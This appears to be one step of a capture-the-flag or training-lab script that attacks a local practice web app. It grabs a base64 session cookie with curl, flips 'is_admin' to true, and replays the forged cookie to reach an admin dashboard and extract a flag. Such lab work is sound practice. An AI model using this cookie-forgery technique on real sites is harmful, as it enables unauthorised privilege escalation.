#!/usr/bin/env bash
# 07 Cookie tampering from a Kali terminal: grab the cookie with curl -c, base64 -d, edit with sed, re-encode.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000
curl -s -c /tmp/wk/w07.jar $T/cookie/login >/dev/null
raw=$(awk '$6=="session_data"{print $7}' /tmp/wk/w07.jar | tr -d '"')
echo "[*] cookie: $raw -> $(echo "$raw" | base64 -d)"
forged=$(echo "$raw" | base64 -d | sed 's/"is_admin": false/"is_admin": true/' | base64 -w0)
curl -s -b "session_data=$forged" $T/cookie/dashboard | tee /tmp/wk/w07 | head -3
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w07 | head -1)"
